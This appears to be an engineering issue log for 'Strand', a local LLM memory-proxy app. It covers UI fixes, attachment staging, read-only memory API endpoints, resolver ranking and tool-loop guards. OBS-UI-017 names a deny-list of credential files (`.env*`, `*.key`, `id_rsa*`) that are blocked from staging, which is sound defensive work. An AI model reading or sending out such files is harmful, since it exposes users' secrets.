* **Resolution:** The 5.2 KB extractor literal (about 19 stacked negations) moved to `prompts.py` as `EXTRACTOR_SYSTEM_PROMPT` (about 3.1 KB, 425 words, roughly 40% smaller) in three tiers: a strict JSON contract, four positive rules (A facts vs. interaction rules, B permanence and critiques, C history vs. invalidation, D forgetting) and three worked triples. The permanence-vs-critique ambiguity is resolved: a direct critique ("actually, stop using diffs") has the same effect as an explicit permanence marker, emitting the new edge plus a `deprecated_edges` entry for the old rule, while transient steering is ignored. Container-noun and telemetry-provenance prose was dropped because `collapse_containers` and `onboarding.telemetry_preference` enforce them in Python. `PERSONALITY_ARCHETYPES` / `FACTUAL_ARCHETYPES` now live in `prompts.py` (re-exported by `common.py`); `extractors.SYSTEM_PROMPT` stays as an alias. Five prompt-text assertions in `tests/test_extractors.py` were updated to the new contract (removed prose is now asserted absent); no behavior tests changed. No schema change. 797 tests pass with `-W error`.

### `OBS-UI-014`: Rigid Assistant Bubble Width — **Resolved**
* **Component:** `src/strand/ui/qml/main.qml` (`proseBubble`), `tests/test_ui.py`
* **Root cause:** The transcript delegate's `Loader` overrides the width of the item it loads. That override squashed the inner component's own width bindings, so the prose card took the slot width instead of hugging its text.
* **Resolution:** `proseBubble` is split into an outer `pbRoot` slot that takes the full available width, and an inner `pb` card that sizes itself from `TextMetrics`. The card width is clamped between `minBubbleWidth` (56px) and `maxBubbleWidth` (`list.width * 0.78`). Short replies are compact pills and long replies wrap at the ceiling.
* **Test:** `test_qml_assistant_prose_bubble_hugs_content` added to `tests/test_ui.py`.

### `OBS-UI-015`: Input Dock Gating During Onboarding — **Resolved**
* **Component:** `src/strand/ui/qml/main.qml` (input dock, first-run setup)
* **Resolution:** The dock is hidden until setup completes (`visible: bridge.isConfigured`), so it cannot take input over the setup wizard. Tab isolation: the input has `activeFocusOnTab` and `enabled` bound to `bridge.isConfigured`, so Tab cannot reach it during setup. On completion, focus is deferred with `Qt.callLater` and then moved to the input via `forceActiveFocus()`, after the dock is visible.

### `OBS-UI-016`: Attachment Ingestion Limited to a Small Dock Drop Target — **Resolved**
* **Component:** `src/strand/ui/qml/main.qml` (`windowDropArea`, `attachButton`, `attachDialog`, `messageInput`), `src/strand/ui/bridge.py` (`pasteClipboardImage`, `primaryRootUrl`)
* **Symptom:** Files could only be dropped on the input dock, and screenshots on the clipboard could not be attached at all.
* **Resolution:** Window-wide `DropArea` (z 50, disabled under the drawer and settings modal, non-blocking for clicks and wheel), a `+` file picker and `Ctrl+V` image staging into `<first_root>/.strand_staging/` (dir `0700`, PNG `0600`) so pasted images pass `is_safe_path` and `read_image`. Staged pastes are not auto-deleted; the operator can remove the folder. Dock geometry is unchanged (BUG-UI-001).
* **Tests:** `tests/test_ui.py` (`test_paste_clipboard_*`, `test_primary_root_url`, `test_qml_window_drop_area_and_attach_controls`).

### `OBS-UI-017`: Out-of-Workspace Attachments, Drag-Over Watermark and Test Teardown Segfault — **Resolved**
* **Component:** `src/strand/ui/bridge.py` (`inspectDroppedFile`, `_stage_copy`, `_cleanup_staging`, `_attachment_preamble`), `src/strand/ui/qml/main.qml`, `tests/test_ui.py` (`_drain_bridges`)
* **Symptom:** Files picked or dropped from `~/Downloads` / `~/Pictures` were either rejected or staged at a path that `read_image`/`read_file` refused with `access_denied`, so Flash-Lite looped until `MAX_TOOL_ITERATIONS`. The empty-state "Ask Strand anything" text overlapped the "Drop files to attach" pill. The UI test run segfaulted intermittently at teardown.
* **Resolution:** `inspectDroppedFile` first applies `is_denied_file()` (`.env*`, `*.key`, `id_rsa*`, ... rejected from anywhere, `denied_file`). Files already inside `workspace_roots` use their canonical path. Other regular files up to `MAX_STAGE_BYTES` (25 MiB) are copied (`O_EXCL`, `0600`) into `<primary_root>/.strand_staging/<ns-timestamp>_<name>` (dir `0700`), so the tools succeed on turn 1. Staged copies (including clipboard pastes) are deleted on `newConversation()` and `shutdown()`, and the dir is removed when empty. With no workspace root, outside files are still `outside_workspace`. With two or more attachments the `[Attached files ...]` header tells the model to call `read_image`/`read_file` for all files in one parallel tool turn. The watermark fades (120 ms) while `windowDropArea.containsDrag`. The `_drain_bridges` fixture now stops timers, shuts down (joins workers), `deleteLater()`s, flushes `DeferredDelete`, runs `gc.collect()` and only then calls `processEvents()`. SEC-NET-007, `is_safe_path` and the deny-list are unchanged; no DDL, no blobs in `memory.db`.
* **Tests:** `tests/test_ui.py` (`test_out_of_workspace_drop_*`, `test_denied_files_never_staged`, `test_multi_attachment_preamble_requests_parallel_reads`).

### `BUG-UI-018`: Multi-Image Attachments Returned an Empty Completion; Misleading Empty-Turn Notice — **Resolved**
* **Component:** `src/strand/ui/bridge.py` (`sendMessage`, `_start_turn`, `_image_data_uris`, `_attachment_preamble`), `src/strand/ui/qml/main.qml` (`emptyNotice`)
* **Symptom:** With 2+ attached images, the text hint asking for parallel `read_image` calls made `gemini-flash-lite-latest` (Google OpenAI-compat) return an empty 0-token completion, and the UI then claimed the tool iteration limit was hit.
* **Resolution:** Attached images are validated through `read_image` and sent as `image_url` data-URI parts alongside the text part of the upstream user message. Non-image files keep the `[Attached files ...]` `read_file` header. `Bridge.history` stores only the prompt and metadata (no base64); `SessionLedger.compact_history` evicts the user `image_url` parts on turn 2+. No DDL; nothing enters `memory.db`. The empty-turn notice now reads "No response returned by upstream model."
* **Tests:** `tests/test_ui.py` (`test_send_message_images_are_inline_multimodal_parts`, `test_compact_history_evicts_user_image_url_parts`, `test_attachment_preamble_lists_only_non_images`, `test_empty_turn_notice_is_upstream_accurate`).

### `OBS-UI-019`: Tiered Session History & Graph-Distilled Continuity Recall
- **Component:** `src/strand/ui/bridge.py`, `src/strand/ui/qml/main.qml`, `src/strand/proxy.py`, `src/strand/db.py`
- **Symptom:** Typing `/new` (or `Ctrl+L`) discards the active UI transcript with no way to browse or switch back to concurrent workstreams[cite: 1, 2]. Storing unbounded verbatim transcripts in `memory.db` would violate the core invariant that SQLite remains a lean cognitive graph rather than a raw chat log[cite: 1, 10].
- **Design Plan:**
  - **Tier 1 (Hot Local Ring Buffer):** Maintain a client-side, capped ring buffer of the last 15–20 active sessions under `~/.local/share/strand/ui_sessions/` (`0700`/`0600`). Private turns (`/private on`) are never persisted to disk[cite: 1], and sessions aging past the cap are unlinked automatically so `memory.db` never stores raw message blobs[cite: 1, 10].
  - **Tier 2 (Cold Graph Summary Card):** For aged sessions whose local transcript has rotated out (or older threads queried from `memory.db`'s `episodes` table)[cite: 8], opening the session in the history drawer restores the thread window pinned with a **Distilled Continuity Card** at the top—synthesizing the episode narrative alongside interactive chips for the entities and edges touched during that session[cite: 8].
  - **Drawer UI:** Add a collapsible left session drawer in `main.qml` displaying recent and archived threads by date, derived title, and touched entities, rebinding `X-Session-Id` on selection[cite: 8].

### `OBS-UI-020`: Slash-Command Autocomplete Popover (`/`)
- **Component:** `src/strand/ui/qml/main.qml` (`inputDock`, `messageInput`)
- **Symptom:** Operators have to invoke `/help` or rely on memory to recall available client slash commands (`/new`, `/model`, `/private`, `/onboard`) and their argument syntax.
- **Design Plan:**
  - When `messageInput.text` starts with `/` (prior to whitespace), float a compact, keyboard-navigable popover directly above `inputDock`.
  - Populate the list from the registered client command table with live prefix filtering as the user types, single-line syntax/description hints, and `Up`/`Down` + `Tab`/`Enter` selection to complete or execute the command.

  ### `OBS-POL-008`: Refocus `ACTIVE STANCE` on Organic Drift & Remove Directive Counter
- **Component:** `src/strand/ui/qml/main.qml` (`stanceFooter`), `src/strand/ui/bridge.py` (`refreshActiveStance`), `src/strand/compactor.py`
- **Symptom:** The `N Active Directives in Memory` footer counter reads like internal debug telemetry, and the `ACTIVE STANCE` card remains empty (`0 Active Directives`) during normal organic usage because `trait`/`preference` extraction currently only fires on explicit user steering commands rather than passive multi-session drift (`OBS-POL-005` Phase 2).
- **Design Plan:**
  - **UI Cleanup (`main.qml`):** Remove the `N Active Directives in Memory` counter (`stanceFooter`) from the `ACTIVE STANCE` card so the panel functions purely as a quiet, read-only mirror of learned style and behavioral traits. Explicit directives remain queryable directly in conversation or via the CLI (`strand list`).
  - **Organic Drift Loop (`compactor.py`):** Implement the multi-episode background compaction pass that passively distills recurring communication preferences, register, and stylistic traits (`archetype: trait | preference`, `origin: model_inferred`) from ordinary conversation turns without requiring explicit command markers.

  - **Status (implemented):** `stanceFooter` and `activeStanceCount` removed; `compaction_sweep` in `daemon.py` now runs `SessionCompactor.compact_all()` hourly in the background (fail-open, cancelled on shutdown), so passive compaction happens without the CLI. Tests: `tests/test_compactor.py`, `tests/test_ui.py`.

### `OBS-POL-014`: Recent-First `ACTIVE STANCE` Feed with Provenance Tags
- **Component:** `src/strand/ui/bridge.py` (`_read_stance`), `src/strand/ui/qml/main.qml` (`stanceList`)
- **Change:** the card lists the 5 most recent active stance entries (`e.updated_at DESC, t.id DESC`) as `{text, kind}`; `kind` is `explicit` (amber pill) for `user_explicit` edges and `derived` (cyan pill) otherwise, so operators can tell stated directives from learned drift. No DDL.

### `OBS-POL-015`: Wrapping Provenance Pill Cloud & Crisp 2-4 Word Trait Names — **Resolved**
- **Component:** `src/strand/ui/qml/main.qml` (`stanceList`), `src/strand/ui/bridge.py` (`_read_stance`, `STANCE_LIMIT`), `src/strand/compactor.py`, `src/strand/prompts.py`
- **Symptom:** `ACTIVE STANCE` rendered each full `summary` sentence vertically; long compactor sentences wrapped and overflowed onto `FIBER RETENTION & BOUNDARIES`.
- **Resolution:** dual layer. `entities.summary` stays rich (for `[Persona Stance]` injection and hover tooltips) while `entities.name` is a 2-4 word Title Case label shown in a clipped wrapping `Flow` of up to 10 pills (cyan `derived`, amber `explicit`), tooltip = full summary when different. `activeStanceNodes` now returns `{label, summary, kind}` (the old `text` key is removed; tests updated). Prompts instruct crisp names and that inferred traits describe how the operator communicates, not topics. Supersedes the row layout of `OBS-POL-014`. No DDL. 844 tests pass with `-W error`.

### `OBS-POL-016`: 90-Day Background Decay of `model_inferred` Personality Traits Under Permanent — **Resolved**
- **Component:** `src/strand/common.py` (`DERIVED_PERMANENT_HALF_LIFE_DAYS`, `DECAY_PRIORITY_FLOOR`, `is_derived_personality`), `src/strand/resolver.py` (`effective_priority`, `personality_entities`), `src/strand/ui/bridge.py` (`_read_stance`)
- **Symptom:** under `decay_enabled = False`, unreinforced `model_inferred` traits injected on Turn 1 forever.
- **Resolution:** inferred personality nodes decay on a 90-day half-life even under Permanent and are dropped below `0.15` (~180 days of silence at confidence 0.6) from Turn 1 recall and the `ACTIVE STANCE` pill cloud; `touch_access` reinforces them. Facts, edges and `user_explicit` nodes remain undecayed. No DDL. Tests in `tests/test_decay.py` and `tests/test_ui.py`.

### OBS-API-001: Ephemeral / No-Distill Query Header (`X-Strand-Distill: false`)
- **Area:** Proxy ingress & distillation scheduling (`src/strand/proxy.py`)
- **Observation:** Ambient external consumers (such as `strand-splice` background/hotkey probes) need to query `/v1/chat/completions` with full working-memory context injection without polluting `memory.db` via background distillation (`Model B`). Currently, multi-sentence snippets pass `is_substantive_exchange()` and trigger episode/entity writes even when the probe finds no relevance (`[NO_SIGNAL]`), and `X-Strand-Allow-Private: true` cannot be used as a workaround because it widens egress scope.
- **Proposed Resolution:** Support an optional `X-Strand-Distill: true|false` request header (default `true`). When `false`, `proxy.py` performs normal context resolution and upstream completion while skipping background distillation after the turn completes.
- **Status:** Resolved.
- **Resolution:** `proxy.py` parses `X-Strand-Distill` via `_header_flag` (default `true`; `false`/`0`/`no`/`off` disable, `true`/`1`/`yes`/`on` enable). The flag is passed to `schedule_distillation` on both the non-streaming and streaming `relay` paths; when `false` it logs a skip (no entity names or prompt text) and returns. Context resolution, ledger delta injection/replay and `allow_private` (only `X-Strand-Allow-Private`) are unchanged. No DDL. Tests in `tests/test_proxy.py` (`test_distill_*`): non-streaming and SSE skips leave 0 episodes/new entities, `allow_private` stays false unless explicitly sent, default/`true` still distill.

### OBS-API-002: Default Model Fallback on `/v1/chat/completions`
- **Area:** Proxy request normalization (`src/strand/proxy.py`)
- **Observation:** Local companion clients (such as `strand-splice`) currently fail with HTTP 400 (`model is not specified`) if they omit `"model"` from the `/v1/chat/completions` payload, forcing external tools to either hardcode model IDs or read `~/.config/strand/config.json` directly.
- **Proposed Resolution:** When an incoming `/v1/chat/completions` request omits `"model"` (or sets `"model": "default"`), fall back to `config.model_default` (returning a clear 400 only if `model_default` is also unset). This keeps external clients completely decoupled from Strand's config file.
- **Status:** Resolved.
- **Resolution:** `chat_completions` in `proxy.py` treats an omitted, `null`, blank/whitespace or case-insensitive `"default"` `model` as unset and substitutes `config.model_default` (stripped) into the upstream payload. If `model_default` is also empty it returns a local HTTP 400 (`invalid_request_error`) before any resolution or upstream call; a non-string `model` is 400. Explicit models pass through untouched. No DDL. Tests in `tests/test_proxy.py` (`test_missing_or_default_model_uses_config_model_default`, `test_missing_model_without_model_default_returns_400_locally`). Existing test fixtures that omit `model` now set `model_default="test-model"`; no assertions were relaxed.

### OBS-API-003: Local-Only Memory Probe Endpoint (`POST /v1/memory/probe`)
- **Area:** Daemon HTTP/UDS API (`src/strand/proxy.py`, `src/strand/resolver.py`)
- **Observation:** Ambient splices (like `react`) and future tool coordinators currently have to invoke a full upstream LLM completion—or open `memory.db` directly via SQLite—just to check whether Strand holds relevant context for a given snippet or topic.
- **Proposed Resolution:** Expose a read-only, local-only `POST /v1/memory/probe` endpoint over `strand.sock` (honoring the same fail-closed privacy rules as `/v1/chat/completions`) that runs Strand's existing lexical + `sqlite-vec` resolver and returns matched entities, one-hop edges, and relevance scores without calling an upstream LLM or mutating `SessionLedger`.
- **Status:** Resolved.
- **Resolution:** `POST /v1/memory/probe` in `proxy.py` calls the new read-only `ContextResolver.probe(query, limit, allow_private)`, reusing the lexical + `sqlite-vec` matcher (`match_entities`, with a per-call cap) and `get_entity_subgraph` (one hop, active edges only). It inherits `/v1/*` Bearer auth, requires `application/json` (415), caps the body at 64 KiB (413), rejects bad JSON/missing or blank `query`/non-integer `limit` (400), clamps `limit` to 1..20 (default 5), and fails closed on privacy (`X-Strand-Allow-Private: true` only). It never touches `SessionLedger`, never calls `touch_access`, never calls an upstream model or schedules distillation; internal errors return a generic 500. No DDL. Tests in `tests/test_proxy.py` (`test_probe_*`).

### OBS-RES-001: Entity Resolution Misses Multi-Word / Alphanumeric Names in Natural Sentences
- **Area:** Context resolution & memory probe (`src/strand/resolver.py`)
- **Observation:** Querying both `POST /v1/memory/probe` and `POST /v1/chat/completions` with `"Firmware update fixes Bluetooth wake latency on the Keychron K2 Pro."` (or `"Keychron just released a new QMK/VIA firmware update fixing Bluetooth wake latency on the Q1 Max and K2 Pro."`) returns `matched_entities: 0` and injects zero graph context, despite `Keychron K2 Pro` (ID 14) and `Keychron Q1 Max` (ID 19) existing in `memory.db`.
- **Proposed Resolution:** Audit `ContextResolver.match_entities()` and `_semantic_hits()` in `src/strand/resolver.py` for:
  1. Case-insensitive substring / token-overlap matching on canonical names and aliases (ensuring multi-word alphanumeric names like `Keychron K2 Pro` match inside full sentences).
  2. Vector distance cutoff calibration (`bge-small-en-v1.5`) when embedding full multi-word sentences against short 2–3 word entity names.
- **Status:** Resolved.
- **Root cause:** Lexical matching itself was sound (casefolded whole-word phrase scan of name + aliases; the vector tier is never reached for these queries, so the L2 `distance_threshold` is not involved). The miss came from *ranking under the `max_entities` cap*: candidates were sorted by confidence first, so `0.60` `model_inferred` `Keychron K2 Pro` / `Keychron Q1 Max` lost to higher-confidence single-token noise (`Pro Audio`, `Max Power`, ...) and were cut off, leaving `matches: []` / `entities=0` downstream. Secondary gaps: 2-char alphanumeric model tokens (`k2`, `q1`) were excluded from the token fallback by `MIN_TOKEN_LENGTH = 3`, and non-space whitespace (NBSP/tab/newline) inside a phrase prevented a multi-word match.
- **Resolution:** `src/strand/resolver.py`: (1) strnog hits (exact multi-word phrase, or 2+ distinct matched terms/tokens) rank ahead of weak single-token hits, then confidence/decay priority as before; (2) `MODEL_TOKEN_LENGTH = 2` admits letter+digit tokens like `k2`/`q1` to the token fallback (`_is_usable_token`); (3) query and names are whitespace-normalised via `_fold`. Privacy is unchanged (`allow_private=False` still filters the snapshot before matching), no schema or threshold changes.
- **Tests:** `tests/test_resolver.py` (`test_keychron_*`, `test_model_token_helper_*`, `test_private_multiword_*`) and `tests/test_proxy.py` (`test_probe_endpoint_*keychron*`) cover the standalone query, both natural sentences in `probe()`/`resolve()`/`POST /v1/memory/probe`, `0.60` `model_inferred` entities with decay on and off, and the private-entity boundary.

### OBS-API-004: Read-Only Graph Enumeration & Stats Endpoints (`GET /v1/memory/entities`, `GET /v1/memory/stats`)
- **Area:** Daemon HTTP/UDS API (`src/strand/proxy.py`, `src/strand/db.py` / `src/strand/resolver.py`)
- **Observation:** `POST /v1/memory/probe` requires a non-empty search query, leaving external consumers (such as `strand-splice` `browse` and higher-level Persona coordinators) unable to list entities by archetype (e.g., all active `directive`, `preference`, or `project` nodes) or inspect graph totals over `strand.sock` without guessing keywords or reading `memory.db` directly.
- **Proposed Resolution:** Expose two read-only, local-only endpoints over `strand.sock` (honoring the same Bearer auth and fail-closed privacy rules as `/v1/memory/probe`, never mutating `SessionLedger` or `touch_access`):
  1. `GET /v1/memory/entities` — supports optional query parameters `archetype`, `min_confidence`, `limit` (default `20`, clamped `1..100`), `offset` (default `0`), and `sort` (`updated` | `confidence` | `name`), returning `{"entities": [...], "count": N, "total": M}` with each entity carrying `id`, `name`, `archetype`, `summary`, `confidence`, `origin`, `updated_at`, and `edge_count`.
  2. `GET /v1/memory/stats` — returns lightweight graph counts (`entities`, `edges`, `episodes`, plus breakdown by `archetype`, excluding private entities unless `X-Strand-Allow-Private: true` is sent).
- **Status: Resolved.** Implemented `GET /v1/memory/entities` and `GET /v1/memory/stats` in `src/strand/proxy.py`, backed by `DatabaseManager.list_entities` / `graph_stats` (`src/strand/db.py`, using `PRIVATE_ENTITY_SQL`; no schema change) and thin `ContextResolver` wrappers. Query validation returns 400 (`min_confidence` finite 0..1, `limit` clamped 1..100, `offset >= 0`, `sort` in `updated|confidence|name`); private entities and edges touching them are hidden unless `X-Strand-Allow-Private: true`; no `SessionLedger` or `touch_access` mutation; unexpected errors return a generic 500. Tests in `tests/test_proxy.py` (OBS-API-004 section) cover listing, filters, sorting, pagination, `edge_count`, 400s, stats, privacy, Bearer auth and read-only invariants.

### OBS-API-005: Read-Only Episode Listing Endpoint (`GET /v1/memory/episodes`)
- **Area:** Daemon HTTP/UDS API (`src/strand/proxy.py`, `src/strand/db.py` / `src/strand/resolver.py`)
- **Observation:** Splices could enumerate entities and stats (OBS-API-004) but not the episodic timeline, so recent history could not be browsed over `strand.sock` without reading `memory.db` directly.
- **Proposed Resolution:** Expose a read-only `GET /v1/memory/episodes` with the same Bearer auth, fail-closed privacy and no-mutation guarantees as OBS-API-004; filters `query`, `entity`, `since_days`, `limit` (default 20, clamped 1..100), `offset`; newest-first; returns `{"episodes": [...], "count": N, "total": M}`.
- **Status: Resolved.** Implemented in `src/strand/proxy.py`, backed by `DatabaseManager.list_episodes` (`src/strand/db.py`, using `PRIVATE_ENTITY_SQL`; no schema change) and a thin `ContextResolver.list_episodes`. Episodes referencing a private entity (or with malformed `extracted_entities`) are hidden unless `X-Strand-Allow-Private: true`; 400 on invalid `since_days`/`limit`/`offset`; generic 500 (`episodes_error`); no `SessionLedger` or `touch_access` mutation. Tests in `tests/test_proxy.py` (OBS-API-005 section) cover default ordering, `query`, `entity` (name/alias/id), `since_days`, pagination, 400s, Bearer auth, privacy, read-only invariants and 500 handling.

### OBS-TOOL-001: Empty Completion When the Tool Loop Hits `MAX_TOOL_ITERATIONS` (Gemini OpenAI-compat)
- **Area:** Proxy tool loop (`src/strand/proxy.py`, `src/strand/tools/workspace.py`)
- **Symptom:** The UI showed "No response returned by upstream model." after the model paged through `OBSERVATIONS.md` (~58 KB) with `read_file`. The forced final pass sent `tool_choice: "none"` together with `tools`; Google's endpoint (`models/gemini-flash-lite-latest`) answered HTTP 200 with zero content tokens. Five rounds of 8 KB windows were also too few to finish the file.
- **Status:** Resolved.
- **Resolution:** `MAX_TOOL_ITERATIONS` is now `8`. The guard iteration pops `tools` and `tool_choice` from the outgoing payload, so the model synthesizes from the gathered results. Any completed turn with empty text and no tool calls logs a warning (status, tool rounds, forced flag) in `strand.log`. `read_file`'s description now prefers `grep_workspace` for keyword/section lookups in files over 16 KB.
- **Tests:** `tests/test_proxy_tools.py` (`test_loop_guard_*`) assert 9 upstream requests and that the last omits `tools` and `tool_choice`. No schema change; tool buffers never reach `memory.db`.

## OBS-API-GEMINI-GUARD: Empty forced synthesis on Gemini's OpenAI-compatible endpoint
- **Symptom:** After the tool loop hit `MAX_TOOL_ITERATIONS`, `strand-workbench` showed "No response returned by upstream model." Stripping `tools` from the terminal `guard` request while `role: "tool"` messages were present made `generativelanguage.googleapis.com/v1beta/openai` return an empty 0-token completion. Separately, an empty completion from any model was relayed as an empty body.
- **Status:** Resolved.
- **Resolution:** The `guard` pass keeps `tools`, drops `tool_choice` and appends a user turn instructing a direct answer without tools. An empty completion with no tool calls now yields a clean fallback assistant message (SSE or JSON) explaining the step limit was reached without a summary. Local tool names and redacted arguments log at `DEBUG` only.
- **Tests:** `tests/test_proxy_tools.py` (`test_loop_guard_*`, `test_guard_empty_final_answer_streams_fallback_sse`) assert `tools` stays, the instruction is the last message, and the fallback is returned. No schema change; tool buffers never reach `memory.db`.

## OBS-UI-MODEL-SYNC: Save Routing left the live model on the previous default
- **Symptom:** Clicking *Save Routing* in Strand Calibration wrote `model_default` to `config.json`, but `modelWatermark` and subsequent turns stayed on the old model until `/model` or a GUI restart.
- **Status:** Resolved.
- **Resolution:** `Bridge.saveConfig` now refreshes its in-memory config and re-resolves the session model through `setModel(resolve_model(..., explicit=self._explicit_model))` when `model_default` was saved, emitting `modelChanged` only if the name changed. A constructor `model=` or `$STRAND_UI_MODEL` still pins the session. The atomic `0600` write is unchanged; no schema change.
- **Tests:** `tests/test_ui.py::test_save_config_model_default_syncs_live_model` covers the update, the signal, no emit when unchanged, and both override cases.

### `OBS-PKG-SPLIT-001`: `strand` Name Collision Between Core CLI and Desktop Shell — **Resolved**
* **Component:** `pyproject.toml`, `src/strand/cli.py`, `src/strand/ui/app.py`, `packaging/`, `scripts/`
* **Symptom:** This package installed `~/.local/bin/strand` and `strand-gui`, colliding with the user-facing `strand` front door planned for `strand-splice`.
* **Resolution:** Console scripts are now `strand-core` and `strand-workbench`. `argparse` `prog` is `strand-core`; the workbench window, application name, desktop file name and `StartupWMClass` are `Strand Workbench` / `strand-workbench`; the workbench has no system tray (the tray belongs to `strand-splice`). `packaging/desktop/strand-workbench.desktop` replaces `strand.desktop`, the installer removes the legacy launcher, and `scripts/strand` became `scripts/strand-core`. Systemd unit name, socket path, XDG directories and DB schema are unchanged. Existing installs must re-run `scripts/install.sh`; the unit `ExecStart` is rewritten.
* **Historical note (unification):** the two-window split recorded here (`strand-workbench` in this repo, the `strand` tray/window in `strand-splice`) was later unified into a single `strand` desktop/tray app in this repo (ROADMAP `UNIFY-001`). `strand-core` stays the headless CLI, `strand-splice` became a pure CLI + `strand_splice.core` library, and only `src/strand/ui/` imports it. The `strand-workbench`-has-no-tray and `strand-splice`-owns-the-tray statements above describe the superseded layout.
